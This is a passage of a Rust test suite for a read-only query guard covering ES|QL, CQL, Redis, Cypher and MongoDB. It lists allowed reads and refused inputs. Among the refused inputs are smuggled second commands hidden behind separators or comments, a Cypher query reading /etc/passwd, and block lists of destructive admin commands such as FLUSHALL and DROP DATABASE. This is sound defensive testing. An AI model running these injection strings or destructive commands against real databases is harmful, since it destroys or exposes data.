        (QueryLanguage::Mango, "{\"path\": \"people\"}"),
    ] {
        assert!(
            !classify_in(language, text).allowed_read_only(),
            "{language:?} allowed: {text}"
        );
    }
}

// ---------------------------------------------------------------------------
// ES|QL (Elasticsearch). One query per request and no command that changes
// data, so what matters is which commands run. (DB-019, D-032)
// ---------------------------------------------------------------------------

fn esql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::EsQl, text)
}

#[test]
fn esql_reads_are_allowed() {
    for text in [
        "FROM logs",
        "from logs-* | where status >= 500 | stats count(*) by host | sort host | limit 10",
        "FROM logs, metrics METADATA _index | KEEP _index, message",
        r#"FROM "logs-2024.01" | LIMIT 5"#,
        r#"ROW a = 1, b = "two" | EVAL c = a + 1"#,
        "SHOW INFO",
        "TS metrics | STATS max(cpu) BY host",
        r#"FROM logs | DISSECT message "%{a} %{b}" | GROK message "%{WORD:w}""#,
        "FROM logs | MV_EXPAND tags | RENAME tags AS tag | DROP x",
        "FROM logs | ENRICH hosts ON host WITH owner",
        "FROM logs | LOOKUP JOIN hosts ON host",
        "FROM logs | INLINESTATS c = count(*) BY host",
        "FROM logs | INLINE STATS c = count(*) BY host",
        "FROM logs | SAMPLE 0.1",
        "FROM logs | CHANGE_POINT value ON @timestamp",
        "FROM logs | WHERE message LIKE \"*|*\" // a | COMPLETION in a comment\n| LIMIT 1",
        "FROM logs /* | RERANK */ | KEEP `weird|name`, `back``tick`",
        r#"FROM logs | WHERE msg == """a " | quote""""#,
        r#"FROM logs | EVAL s = "tab\t \"quote\" \\ | not a pipe""#,
        "  // leading comment\nFROM logs",
        "FROM logs | WHERE completion > 1",
    ] {
        let verdict = esql(text);
        assert_eq!(
            verdict.kind,
            Kind::Read,
            "\n  esql: {text}\n  reason: {}",
            verdict.reason
        );
    }
}

#[test]
fn esql_commands_that_are_not_plain_reads_are_refused() {
    for text in [
        "",
        "// only a comment",
        r#"FROM logs | COMPLETION summary = message WITH { "inference_id": "llm" }"#,
        r#"FROM logs | RERANK "query" ON message WITH { "inference_id": "r" }"#,
        r#"FROM logs | EVAL e = TEXT_EMBEDDING("x", "model")"#,
        "FROM logs | FORK (WHERE a > 1) (WHERE b > 1)",
        "FROM logs | FORK (WHERE a > 1 | LIMIT 1) (WHERE b > 1)",
        "FROM logs | ",
        "FROM logs || LIMIT 1",
        "FROM logs | NOT_A_COMMAND x",
        "WHERE x > 1",
        "LIMIT 10",
        "SELECT * FROM logs",
        "DELETE FROM logs",
        "FROM logs | ROW a = 1",
        "| FROM logs",
        "FROM logs; DELETE FROM logs",
    ] {
        assert!(!esql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// Text ES|QL could read differently from the guard.
#[test]
fn esql_text_read_differently_is_refused() {
    for text in [
        "FROM logs /* /* nested */ | COMPLETION x */",
        "FROM logs // comment\u{2028}| COMPLETION x",
        "FROM logs // comment\u{85}| LIMIT 1",
        "FROM logs | WHERE a == \"unterminated",
        "FROM logs | WHERE a == \"line\nbreak\" | LIMIT 1",
        "FROM logs | WHERE a == \"\"\"unterminated",
        "FROM logs | WHERE a == \"\"\"line\nbreak\"\"\"",
        "FROM logs | KEEP `unterminated",
        "FROM logs /* unterminated",
        r#"FROM logs | WHERE a == "bad \x escape""#,
        "FROM logs\0| COMPLETION x",
        "FROM logs | EVAL a = 1 \u{1b}[2J",
        "FROM logs |\u{a0}LIMIT 1",
    ] {
        assert!(!esql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

// ---------------------------------------------------------------------------
// CQL (Cassandra, ScyllaDB). The server runs one statement per request, and
// only SELECT and DESCRIBE read. (DB-020, D-032)
// ---------------------------------------------------------------------------

fn cql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Cql, text)
}

#[test]
fn cql_reads_are_allowed() {
    for text in [
        "SELECT * FROM ks.t",
        "select a, b from t where id = 1;",
        "SELECT JSON * FROM t",
        "SELECT DISTINCT k FROM t",
        "SELECT * FROM t WHERE c > 1 ALLOW FILTERING",
        "SELECT count(*) FROM t",
        "SELECT * FROM \"MyTable\"",
        "SELECT * FROM t WHERE s = 'it''s; DROP TABLE t'",
        "SELECT * FROM t WHERE s = 'a\\' -- a backslash ends nothing in CQL",
        "SELECT * FROM t -- trailing\n",
        "SELECT * FROM t // also a comment",
        "SELECT * FROM t /* block; INSERT */",
        "SELECT $$ ; DROP TABLE t $$ FROM t",
        "SELECT * FROM t WHERE token(k) > -100 LIMIT 10",
        "SELECT writetime(v), ttl(v) FROM t",
        "SELECT * FROM t WHERE k IN (1, 2) PER PARTITION LIMIT 1",
        "SELECT * FROM t USING TIMEOUT 5s",
        "DESCRIBE KEYSPACES",
        "DESC TABLE ks.t",
        "describe schema",
    ] {
        let verdict = cql(text);
        assert_eq!(
            verdict.kind,
            Kind::Read,
            "\n  cql: {text}\n  reason: {}",
            verdict.reason
        );
    }
}

#[test]
fn cql_changes_and_session_commands_are_refused() {
    for (text, kind) in [
        ("INSERT INTO t (k) VALUES (1)", Kind::Write),
        ("UPDATE t SET v = 1 WHERE k = 1", Kind::Write),
        ("DELETE FROM t WHERE k = 1", Kind::Write),
        ("BEGIN BATCH INSERT INTO t (k) VALUES (1); APPLY BATCH", Kind::Multiple),
        (
            "BEGIN UNLOGGED BATCH INSERT INTO t (k) VALUES (1) APPLY BATCH",
            Kind::Write,
        ),
        ("CREATE TABLE t (k int PRIMARY KEY)", Kind::Ddl),
        ("ALTER TABLE t ADD v int", Kind::Ddl),
        ("DROP KEYSPACE ks", Kind::Ddl),
        ("TRUNCATE t", Kind::Ddl),
        ("GRANT SELECT ON ks.t TO r", Kind::Ddl),
        ("REVOKE SELECT ON ks.t FROM r", Kind::Ddl),
        ("USE ks", Kind::Session),
        ("SELECT * FROM t; DELETE FROM t WHERE k = 1", Kind::Multiple),
        ("", Kind::Empty),
        ("-- only a comment", Kind::Empty),
    ] {
        let verdict = cql(text);
        assert_eq!(verdict.kind, kind, "\n  cql: {text}\n  reason: {}", verdict.reason);
    }
    for text in [
        "LIST ROLES",
        "LIST ALL PERMISSIONS",
        "CONSISTENCY ALL",
        "COPY t TO 'out.csv'",
        "SOURCE 'commands.cql'",
        "TRACING ON",
        "SELECT * FROM t\0",
        "SELECT * FROM t \u{1b}[2J",
    ] {
        assert!(!cql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

/// Text that the server could split differently from the guard.
#[test]
fn cql_text_read_differently_is_refused() {
    for text in [
        "SELECT * FROM t -- x\u{2028}; DROP TABLE t",
        "SELECT * FROM t // x\u{85}; DROP TABLE t",
        "SELECT * FROM t -- x\r'; DROP TABLE t; --'",
        "SELECT * FROM t /* /* */ ; DROP TABLE t */",
        "SELECT * FROM t /* unterminated",
        "SELECT $$ unterminated FROM t",
        "SELECT * FROM t WHERE a = 'unterminated",
        "SELECT * FROM \"unterminated",
    ] {
        assert!(!cql(text).allowed_read_only(), "allowed: {text:?}");
    }
}

// ---------------------------------------------------------------------------
// Redis and Valkey (DB-021). Each accepted input becomes one RESP argument array.
// ---------------------------------------------------------------------------

#[test]
fn redis_reads_are_allowed() {
    for text in [
        "pInG",
        "  GET a  ",
        "GET ''",
        "MGET a b c",
        "strlen k",
        "GETRANGE k 0 -1",
        "EXISTS a b",
        "TYPE k",
        "TTL k",
        "PTTL k",
        "EXPIRETIME k",
        "PEXPIRETIME k",
        "HGET h f",
        "HMGET h a b",
        "HGETALL h",
        "HKEYS h",
        "HVALS h",
        "HLEN h",
        "HEXISTS h f",
        "HSTRLEN h f",
        "HRANDFIELD h 2 WITHVALUES",
        "HSCAN h 0",
        "LRANGE l 0 9",
        "LLEN l",
        "LINDEX l -1",
        "LPOS l x COUNT 1",
        "SMEMBERS s",
        "SISMEMBER s x",
        "SMISMEMBER s a b",
        "SCARD s",
        "SRANDMEMBER s 2",
        "SSCAN s 0 COUNT 1000",
        "SINTER a b",
        "SUNION a b",
        "SDIFF a b",
        "SINTERCARD 2 a b",
        "ZRANGE z 0 -1 WITHSCORES",
        "ZRANGE z 0 1 BYSCORE",
        "ZRANGEBYLEX z - +",
        "ZREVRANGEBYSCORE z +inf -inf",
        "ZSCORE z x",
        "ZMSCORE z a b",
        "ZRANK z x",
        "ZREVRANK z x",
        "ZCARD z",
        "ZCOUNT z 0 1",
        "ZLEXCOUNT z - +",
        "ZRANDMEMBER z",
        "ZSCAN z 0",
        "ZINTER 2 a b",
        "ZUNION 2 a b",
        "ZDIFF 2 a b",
        "ZINTERCARD 2 a b",
        "XRANGE x - + COUNT 3",
        "XREVRANGE x + -",
        "XLEN x",
        "XINFO sTrEaM x",
        "XINFO GROUPS x",
        "XINFO CONSUMERS x g",
        "GEOPOS g city",
        "GEODIST g a b km",
        "GEOHASH g city",
        "GEOSEARCH g FROMMEMBER a BYRADIUS 1 km",
        "GEORADIUS_RO g 1 2 3 km",
        "GEORADIUSBYMEMBER_RO g a 2 km",
        "BITCOUNT k",
        "BITPOS k 1",
        "GETBIT k 42",
        "BITFIELD_RO k GET u8 0",
        "LCS a b LEN",
        "SORT_RO list DESC",
        "SCAN 0 MATCH user:* COUNT 10",
        "DBSIZE",
        "TIME",
        "ECHO ok",
        "OBJECT ENCODING k",
        "OBJECT REFCOUNT k",
        "OBJECT IDLETIME k",
        "OBJECT FREQ k",
        "MEMORY USAGE k SAMPLES 3",
        "JSON.GET doc $.name",
        "JSON.TYPE doc",
        "JSON.STRLEN doc",
        "JSON.ARRLEN doc",
        "JSON.OBJKEYS doc",
        "FT.SEARCH idx \"red shoes\" LIMIT 0 5",
        "FT.INFO idx",
        "TS.RANGE series - +",
        "TS.GET series",
        // Redis 8 and module reads. (DB-042)
        "JSON.MGET a b $.name",
        "JSON.OBJLEN doc",
        "FT.SEARCH idx * RETURN 2 name price SORTBY price DESC LIMIT 0 10 DIALECT 2",
        "FT.SEARCH idx \"@vec:[VECTOR_RANGE 0.2 $v]\" PARAMS 2 v blob",
        "FT.AGGREGATE idx * GROUPBY 1 @brand REDUCE COUNT 0 AS n SORTBY 2 @n DESC",
        "FT._LIST",
        "FT.EXPLAIN idx \"red shoes\"",
        "FT.TAGVALS idx colour",
        "FT.SYNDUMP idx",
        "TS.REVRANGE series - + COUNT 10",
        "TS.MGET FILTER sensor=1",
        "TS.MRANGE - + WITHLABELS FILTER sensor=1",
        "TS.MREVRANGE - + FILTER area=north",
        "TS.INFO series",
        "TS.QUERYINDEX sensor=1",
        "BF.EXISTS bf a",
        "BF.MEXISTS bf a b",
        "BF.INFO bf",
        "BF.CARD bf",
        "CF.EXISTS cf a",
        "CF.MEXISTS cf a b",
        "CF.COUNT cf a",
        "CF.INFO cf",
        "CMS.QUERY cms a b",
        "CMS.INFO cms",
        "TOPK.QUERY tk a",
        "TOPK.LIST tk WITHCOUNT",
        "TOPK.INFO tk",
        "TDIGEST.QUANTILE td 0.5 0.9",
        "TDIGEST.CDF td 10",
        "TDIGEST.MIN td",
        "TDIGEST.MAX td",
        "TDIGEST.INFO td",
        "TDIGEST.RANK td 3",
        "TDIGEST.TRIMMED_MEAN td 0.1 0.9",
        "VSIM vs ELE a COUNT 5 WITHSCORES",
        "VCARD vs",
        "VDIM vs",
        "VEMB vs a",
        "VGETATTR vs a",
        "VINFO vs",
        "VLINKS vs a WITHSCORES",
        "VRANDMEMBER vs 3",
        "VISMEMBER vs a",
        // FalkorDB: the server refuses writes inside RO_QUERY.
        "GRAPH.RO_QUERY social \"MATCH (p:Person) RETURN p.name LIMIT 5\"",
        "GRAPH.LIST",
        "GET 'a; SET b 1'",
        r#"GET "k\x00\xFF\r\n""#,
        r#"ECHO 'it\'s SET'"#,
        r#"ECHO "escapes \a\b\n\r\t\\\"""#,
    ] {
        let verdict = classify_in(QueryLanguage::Redis, text);
        assert!(verdict.allowed_read_only(), "{text:?}: {}", verdict.reason);
    }
}

#[test]
fn redis_writes_scripts_admin_and_unbounded_commands_are_refused() {
    for command in "
        SET SETNX SETEX PSETEX MSET MSETNX GETSET GETDEL GETEX APPEND SETRANGE INCR INCRBY
        INCRBYFLOAT DECR DECRBY DEL UNLINK EXPIRE PEXPIRE EXPIREAT PEXPIREAT PERSIST RENAME
        RENAMENX COPY RESTORE MIGRATE MOVE SWAPDB TOUCH FLUSHALL FLUSHDB HSET HSETNX HMSET
        HDEL HINCRBY HINCRBYFLOAT HEXPIRE HPEXPIRE HEXPIREAT HPEXPIREAT HPERSIST HGETDEL HGETEX HSETEX
        LPUSH LPUSHX RPUSH RPUSHX LPOP RPOP BLPOP BRPOP BLMOVE LMOVE LMPOP BLMPOP LSET LTRIM
        LINSERT LREM RPOPLPUSH BRPOPLPUSH SADD SREM SPOP SMOVE SINTERSTORE SUNIONSTORE SDIFFSTORE
        ZADD ZINCRBY ZREM ZREMRANGEBYRANK ZREMRANGEBYSCORE ZREMRANGEBYLEX ZRANGESTORE
        ZINTERSTORE ZUNIONSTORE ZDIFFSTORE ZPOPMIN ZPOPMAX BZPOPMIN BZPOPMAX ZMPOP BZMPOP
        XADD XDEL XTRIM XSETID XACK XCLAIM XAUTOCLAIM XGROUP XREAD XREADGROUP
        GEOADD GEORADIUS GEORADIUSBYMEMBER GEOSEARCHSTORE SETBIT BITFIELD BITOP PFADD PFCOUNT
        PFMERGE SORT KEYS EVAL EVALSHA EVAL_RO EVALSHA_RO FCALL FCALL_RO SCRIPT FUNCTION
        MULTI EXEC DISCARD WATCH UNWATCH WAIT WAITAOF MONITOR PUBLISH SPUBLISH SUBSCRIBE
        PSUBSCRIBE SSUBSCRIBE UNSUBSCRIBE PUBSUB CLIENT CONFIG DEBUG ACL SLOWLOG LATENCY
        MODULE SHUTDOWN SAVE BGSAVE BGREWRITEAOF REPLICAOF SLAVEOF FAILOVER CLUSTER SELECT
        DUMP RESET QUIT HELLO AUTH INFO SYNC PSYNC REPLCONF READONLY READWRITE COMMAND
        JSON.SET JSON.DEL FT.CREATE FT.DROPINDEX FT.CURSOR TS.ADD TS.DEL UNKNOWN
        JSON.MSET JSON.MERGE JSON.ARRAPPEND JSON.ARRINSERT JSON.ARRPOP JSON.ARRTRIM JSON.NUMINCRBY
        JSON.NUMMULTBY JSON.STRAPPEND JSON.TOGGLE JSON.CLEAR JSON.FORGET JSON.DEBUG FT.CONFIG
        FT.ALIASADD FT.ALIASDEL FT.ALIASUPDATE FT.ALTER FT.SUGADD FT.SUGDEL FT.DICTADD FT.DICTDEL
        FT.SYNUPDATE FT.DROP FT.PROFILE FT.SPELLCHECK TS.CREATE TS.ALTER TS.MADD TS.INCRBY TS.DECRBY
        TS.CREATERULE TS.DELETERULE BF.ADD BF.MADD BF.RESERVE BF.INSERT BF.LOADCHUNK BF.SCANDUMP
        CF.ADD CF.ADDNX CF.INSERT CF.INSERTNX CF.DEL CF.RESERVE CF.COMPACT CF.LOADCHUNK CF.SCANDUMP
        CMS.INITBYDIM CMS.INITBYPROB CMS.INCRBY CMS.MERGE TOPK.ADD TOPK.INCRBY TOPK.RESERVE
        TDIGEST.ADD TDIGEST.CREATE TDIGEST.RESET TDIGEST.MERGE VADD VREM VSETATTR GRAPH.QUERY
        GRAPH.DELETE GRAPH.COPY GRAPH.CONFIG GRAPH.CONSTRAINT GRAPH.BULK GRAPH.PROFILE GRAPH.SLOWLOG
        GRAPH.EXPLAIN
    "
    .split_whitespace()
    {
        assert!(
            !classify_in(QueryLanguage::Redis, &format!("{command} key")).allowed_read_only(),
            "{command}"
        );
    }
}

#[test]
fn redis_ambiguous_inputs_and_mutating_options_are_refused() {
    for text in [
        // An aggregation cursor lives on the server until it is deleted.
        "FT.AGGREGATE idx * WITHCURSOR COUNT 10",
        "FT.AGGREGATE idx",
        "GRAPH.RO_QUERY social",
        "VSIM vs",
        "",
        " \t",
        "GET",
        "GET a SET b c",
        "GET a GET b",
        "PING; SET x y",
        "GET a;DEL b",
        "MGET a ; DEL b",
        "MGET a | SET b c",
        "MGET a # SET b c",
        "MGET a /* SET b */",
        "GET a -- hi\nSET b c",
        "GET a\rDEL b",
        "GET a\r\nGET b",
        "GET a\0SET x",
        "GET a\u{85}SET b",
        "GET a\u{2028}DEL b",
        "GET a\u{2029}DEL b",
        "GET 'a\u{2028}DEL b'",
        "GET \"a\nSET b c\"",
        "GET 'unterminated",
        "GET \"unterminated",
        "GET \"a\"DEL",
        "GET 'a' 'b'",
        "MGET a $(SET x y)",
        "(GET key)",
        "ＧＥＴ key",
        "gEtDeL k",
        r#""\x53ET" a b"#,
        r#"ECHO "a\"; SET b c"#,
        "XINFO HELP",
        "OBJECT HELP",
        "OBJECT DELETE x",
        "MEMORY PURGE",
        "CONFIG GET *",
        "CLIENT LIST",
        "INFO keyspace",
        "zRaNgE z 0 -1 sToRe dst",
        "SORT_RO a STORE dst",
        "GEORADIUS_RO g 1 2 3 km STOREDIST dest",
        "BITFIELD_RO k SET u8 0 0",
        "BITFIELD_RO k GET u8 0 INCRBY u8 0 2",
    ] {
        assert!(!classify_in(QueryLanguage::Redis, text).allowed_read_only(), "{text:?}");
    }
}

#[test]
fn redis_bitmap_offsets_and_geo_argument_boundaries() {
    assert!(classify_in(QueryLanguage::Redis, "BITFIELD_RO bits GET u8 #10").allowed_read_only());
    for command in [
        "GEOSEARCH locations",
        "GEOSEARCH locations ASC",
        "GEOSEARCH locations FROMMEMBER home",
        "GEOSEARCH locations BYRADIUS 2 km",
        "GEOSEARCH locations FROMMEMBER home BYRADIUS 2 km STORE copy",
        "SSCAN s 0 NOVALUES",
        "ZSCAN z 0 NOVALUES",
    ] {
        assert!(
            !classify_in(QueryLanguage::Redis, command).allowed_read_only(),
            "{command}"
        );
    }
}

#[test]
fn redis_complete_mutating_and_administrative_forms_are_refused() {
    for command in [
        "SET a b",
        "SET k v GET",
        "GETEX k PERSIST",
        "SETBIT k 0 1",
        "ZADD z 1 member",
        "HSET map field value",
        "LPUSH l value",
        "SADD s value",
        "XADD events * field value",
        "PFCOUNT sketch",
        "SINTERSTORE dest a b",
        "ZINTERSTORE dest 2 a b",
        "SORT list STORE out",
        "XREADGROUP GROUP g c BLOCK 0 STREAMS s >",
        "EVAL_RO 'return 1' 0",
        "FCALL_RO fn 0",
        "CONFIG SET maxmemory 1",
        "CLIENT PAUSE 1000",
        "ACL SETUSER x on",
        "MODULE LOAD module",
        "SCRIPT FLUSH",
        "FUNCTION DELETE lib",
        "BGREWRITEAOF",
        "FLUSHALL ASYNC",
        "PUBLISH channel value",
        "MULTI",
        "EXEC",
        "MONITOR",
        "WAIT 1 100",
        "WAITAOF 1 1 300",
        "INFO replication",
        "FT.CURSOR READ idx 1",
        "JSON.SET k $ 3",
        "TS.ADD series * 2",
        "CLUSTER SLOTS",
    ] {
        assert!(
            !classify_in(QueryLanguage::Redis, command).allowed_read_only(),
            "{command}"
        );
    }
}

// ---------------------------------------------------------------------------
// Cypher (Neo4j, DB-009). Both HTTP APIs execute the same guarded language.
// ---------------------------------------------------------------------------

#[test]
fn cypher_reads_include_patterns_projections_and_scoped_reads() {
    for query in [
        "RETURN 1 AS ok;",
        "/* before */ MaTcH (n:`People``s` {id: $id}) // note\r\nRETURN n",
        "MATCH p=(a)-[r:KNOWS*1..3]->(b) WHERE a.age >= 18 AND b.name IS NOT NULL RETURN p",
        "OPTIONAL MATCH (n) WITH n WHERE n.id IN [1, 2] RETURN DISTINCT n.id ORDER BY n.id DESC SKIP 1 LIMIT 2",
        "UNWIND range(1, 5) AS x RETURN x UNION ALL RETURN 0 AS x",
        "WITH 1 AS x CALL { WITH x RETURN x + 1 AS y } RETURN y",
        "CALL { CALL { RETURN 1 AS x } RETURN x } RETURN x",
        "MATCH (n) WHERE EXISTS { MATCH (n)-->(m) WHERE m.id = 1 } RETURN n",
        "MATCH (n) RETURN COUNT { (n)-->() }, COLLECT { MATCH (n)-->(m) RETURN m.name }",
        "RETURN {name: 'CREATE; SET', items: [1, null, false]}, `DELETE`, $limit",
        r#"RETURN 'Jo\'s', "a\"b", 'a\\b', '\t\n\r'"#,
        "RETURN point.distance(point({x: 0, y: 0}), point({x: 1, y: 2}))",
        "RETURN [x IN [1, 2, 3] WHERE x > 1 | x * 2]",
        "EXPLAIN MATCH (a)<-[:LIKES]-(b) RETURN count(*)",
        "SHOW DATABASES YIELD name WHERE name = 'neo4j' RETURN name",
        "SHOW INDEXES",
        "SHOW CONSTRAINTS",
        "SHOW PROCEDURES",
        "SHOW FUNCTIONS",
        "RETURN 1 AS n ORDER BY n OFFSET 0 LIMIT 1",
        "CALL db.labels() YIELD label RETURN label",
        "CALL db.relationshipTypes()",
        "CALL db.propertyKeys()",
        "CALL db.schema.visualization()",
        "CALL db.schema.nodeTypeProperties()",
        "CALL db.schema.relTypeProperties()",
        "CALL dbms.components()",
    ] {
        let verdict = classify_in(QueryLanguage::Cypher, query);
        assert!(verdict.allowed_read_only(), "{query}: {verdict:?}");
    }
}

#[test]
fn cypher_refuses_writes_admin_unknown_clauses_and_external_calls() {
    for query in [
        "CREATE (n)",
        "MATCH (n) mErGe (n)-[:R]->()",
        "MATCH (n) DELETE n",
        "MATCH (n) DETACH DELETE n",
        "MATCH (n) SET n.flag = true",
        "MATCH (n) REMOVE n:A",
        "FOREACH (i IN [1] | CREATE ())",
        "INSERT (:Person)",
        "MATCH (n) FINISH",
        "LOAD CSV FROM 'file:///a' AS r RETURN r",
        "USE system SHOW DATABASES",
        "MATCH (n) WITH n LOAD /* x */ CSV FROM 'https://example.invalid' AS r RETURN r",
        "CALL { RETURN 1 AS x } IN TRANSACTIONS RETURN x",
        "CALL { RETURN 1 AS x } IN 2 CONCURRENT TRANSACTIONS RETURN x",
        "PROFILE MATCH (n) SET n.x=1 RETURN n",
        "EXPLAIN CREATE (n)",
        "CALL { MATCH (a) CALL { MATCH (b) DELETE b } RETURN a } RETURN 1",
        "RETURN EXISTS { CREATE (n) }",
        "RETURN COUNT { MATCH (n) DELETE n }",
        "RETURN COLLECT { USE other MATCH (n) RETURN n }",
        "RETURN 1 AS n UNION CREATE (n)",
        "CREATE DATABASE a",
        "DROP DATABASE b",
        "ALTER DATABASE a SET ACCESS READ WRITE",
        "CREATE USER u SET PASSWORD 'p'",
        "ALTER CURRENT USER SET PASSWORD FROM 'p' TO 'q'",
        "CREATE ROLE r",
        "RENAME ROLE r TO s",
        "DROP USER u",
        "DROP ROLE r",
        "CREATE CONSTRAINT c FOR (n:L) REQUIRE n.x IS UNIQUE",
        "DROP CONSTRAINT c",
        "CREATE INDEX i FOR (n:L) ON (n.x)",
        "DROP INDEX i",
        "CREATE ALIAS a FOR DATABASE b",
        "GRANT ROLE r TO u",
        "DENY TRAVERSE ON GRAPH * TO r",
        "REVOKE ROLE r FROM u",
        "START DATABASE d",
        "STOP DATABASE d",
        "TERMINATE TRANSACTIONS 't'",
        "ENABLE SERVER 's'",
        "DEALLOCATE DATABASES FROM SERVER 's'",
        "REALLOCATE DATABASES",
        "SHOW TRANSACTIONS YIELD transactionId TERMINATE TRANSACTIONS transactionId",
        "SHOW SOMETHING",
        "SHOW SETTINGS YIELD * SET n.x = 1",
        "MATCH (n) FUTURECOMMAND n RETURN n",
        "RETURN 1 SOMETHING ELSE",
        "CALL apoc.load.json('https://example.invalid')",
        "CALL gds.graph.drop('g')",
        "CALL strange.proc",
        "OPTIONAL CALL evil.proc()",
        "CALL db.labels.more()",
        "CALL db.Labels()",
        "CALL db.labels() YIELD label CALL db.createLabel(label)",
        "RETURN apoc.text.join(['x'], '')",
        "RETURN gds.version()",
        "RETURN private.send(1)",
        "RETURN `apoc` /*x*/ . `load`.json('x')",
        "RETURN unknownFunction()",
        "RETURN [x IN [1] | x.evil()]",
        "RETURN {k: genai.vector.encode('x','p',{})}",
    ] {
        let verdict = classify_in(QueryLanguage::Cypher, query);
        assert!(!verdict.allowed_read_only(), "{query}: {verdict:?}");
    }
}

#[test]
fn cypher_refuses_ambiguous_text_separators_and_unbalanced_groups() {
    for query in [
        "",
        "// only",
        "RETURN 1; RETURN 2",
        "RETURN ';'; // skip\n CREATE ()",
        "RETURN 1 // ignored\n WITH 2 AS x CREATE ()",
        "RETURN 1 // a\r CREATE ()",
        "RETURN 1 // a\u{0085} CREATE ()",
        "RETURN 1 // a\u{2028} CREATE ()",
        "RETURN 1 // a\u{2029} CREATE ()",
        "RETURN 1 /* a\u{2028} b */",
        "RETURN 1 /* a /* b */ CREATE () */",
        "RETURN 1 /* unterminated",
        "RETURN 'oops",
        "RETURN `unclosed",
        r"RETURN 'bad\q'",
        r#"RETURN "bad\x41""#,
        r"RETURN 1 // \u000a CREATE ()",
        r"RETURN `label\u0060`",
        r"RETURN 'x\u0027 WITH 1 AS n CREATE () //'",
        "RETURN 1\0",
        "RETURN 1\u{00a0}CREATE ()",
        "RETURN (1]",
        "CALL { }",
        "RETURN [COUNT { RETURN 1 }",
        "CALL { RETURN 1; MATCH (n) RETURN n }",
        "RETURN $",
        "RETURN 1 AS n; /*x*/ DELETE n",
        "CYPHER runtime=slotted MATCH (n) RETURN n",
    ] {
        assert!(
            !classify_in(QueryLanguage::Cypher, query).allowed_read_only(),
            "{query:?}"
        );
    }
    let deep = format!("RETURN {}1{}", "(".repeat(4096), ")".repeat(4096));
    assert!(!classify_in(QueryLanguage::Cypher, &deep).allowed_read_only());
}

#[test]
fn cypher_scoped_calls_common_names_and_hidden_calls() {
    for query in [
        "WITH 1 AS x CALL (x) { RETURN x + 1 AS y } RETURN y",
        "CALL (*) { RETURN 1 AS one } RETURN one",
        "MATCH (start)-[r]->(end) RETURN start, end",
        "OPTIONAL CALL db.labels() YIELD label RETURN label",
        "SHOW ALL INDEXES",
        "SHOW RANGE INDEXES YIELD name",
        "SHOW NODE KEY CONSTRAINTS",
        "SHOW DATABASE neo4j YIELD name, currentStatus",
        "MATCH (n) WHERE exists(n.name) RETURN n",
        "MATCH (n) RETURN n {.name, friends: size([(n)--() | 1])}",
        "MATCH (n:Person WHERE n.age > 1) RETURN n.name AS `call`",
    ] {
        let verdict = classify_in(QueryLanguage::Cypher, query);
        assert!(verdict.allowed_read_only(), "{query}: {verdict:?}");
    }
    for query in [
        "RETURN {k: apoc.text.join(['a'], '')}",
        "RETURN {k: [1, gds.version()]}",
        "RETURN $p.json('x')",
        "RETURN `myFunc`(1)",
        "RETURN n.`load`.json('x')",
        "CALL (x) { CREATE () }",
        "WITH 1 AS x CALL (x) { LOAD CSV FROM 'file:///etc/passwd' AS r RETURN r } RETURN 1",
        "CALL (x) RETURN 1",
        "RETURN 1 AS x UNION FOO RETURN 2 AS x",
        "MATCH (n) SHOW USERS",
        "SHOW USERS",
        "SHOW CURRENT USER",
        "SHOW PRIVILEGES",
        "SHOW TRANSACTIONS",
        "SHOW SETTINGS",
        "SHOW SERVERS",
        "CALL dbms.setConfigValue('a', 'b')",
        "CALL `db.labels`()",
    ] {
        let verdict = classify_in(QueryLanguage::Cypher, query);
        assert!(!verdict.allowed_read_only(), "{query}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// MQL (MongoDB). Both input forms produce the command checked here. (DB-008)
// ---------------------------------------------------------------------------

#[test]
fn mql_plain_reads() {
    for query in [
        "db.people.find({})",
        "db.people.find({age: {$gte: 21}, name: 'drop(); //',}, {age:1}).sort({age:-1}).skip(1).limit(4)",
        "db.people.find().projection({a:1})",
        "db.people.countDocuments({a: null})",
        "db.people.distinct('role', {active:true})",
        "db.getCollectionNames()",
        r#"{"find":"people","filter":{"_id":{"$oid":"00112233445566778899aabb"}}}"#,
        "db.a.find({o:ObjectId('00112233445566778899aabb'), u:UUID('00112233-4455-6677-8899-aabbccddeeff')})",
        "db.a.find({d:ISODate('1970-01-01T00:00:00Z'), e:new Date('2020-02-29'), t:Timestamp(42, 2)})",
        "db.a.find({v:NumberLong('9007199254740993'), n:NumberInt(2), m:NumberDecimal('1.000000000000000000001')})",
        "db.a.aggregate([{$match:{x:1}},{$set:{a:1}},{$facet:{counts:[{$count:'n'}]}},{$unset:'x'}])",
        "db.a.aggregate([{$lookup:{from:'b',pipeline:[{$limit:1}],as:'b'}},{$unionWith:{coll:'c',pipeline:[{$sort:{x:1}}]}}])",
        r#"{"listCollections":1,"nameOnly":true}"#,
        r#"{"listIndexes":"a"}"#,
        r#"{"dbStats":1}"#,
        r#"{"collStats":"c"}"#,
        r#"{"count":"c","query":{"x":1}}"#,
        r#"{"distinct":"c","key":"a"}"#,
    ] {
        let verdict = classify_in(QueryLanguage::Mql, query);
        assert!(verdict.allowed_read_only(), "{query}: {}", verdict.reason);
    }
}

#[test]
fn mql_only_one_parsed_read_command() {
    for cmd in [
        "insert",
        "update",
        "delete",
        "bulkWrite",
        "findAndModify",
        "create",
        "drop",
        "dropDatabase",
        "renameCollection",
        "createIndexes",
        "dropIndexes",
        "collMod",
        "convertToCapped",
        "mapReduce",
        "eval",
        "aggregateOther",
        "applyOps",
        "createUser",
        "dropUser",
        "grantRolesToUser",
        "revokeRolesFromUser",
        "setParameter",
        "shutdown",
        "serverStatus",
        "replSetReconfig",
        "getMore",
        "killCursors",
        "killOp",
        "saslStart",
        "commitTransaction",
        "abortTransaction",
        "configureFailPoint",
        "explain",
        "profile",
        "listDatabases",
        "FIND",
        "unknown",
    ] {
        let raw = format!(r#"{{"{cmd}":"t"}}"#);
        assert!(!classify_in(QueryLanguage::Mql, &raw).allowed_read_only(), "{raw}");
    }
    for query in [
        "db.a.drop()",
        "db.a.FiNd({})",
        "db.a.find({}); db.a.remove({})",
        "db.a.find() db.b.find()",
        "db.a.find()\u{2028}db.b.drop()",
        "db.a.find() // x\u{0085}db.a.drop()",
        "/* a */ db.a.find()",
        "db.a.find(/* /* */ 1 */)",
        "db.a.find({x:'oops\u{2029}end'})",
        "db.a.find({x:'oops})",
        "db.a.find({x:';'}).deleteOne({})",
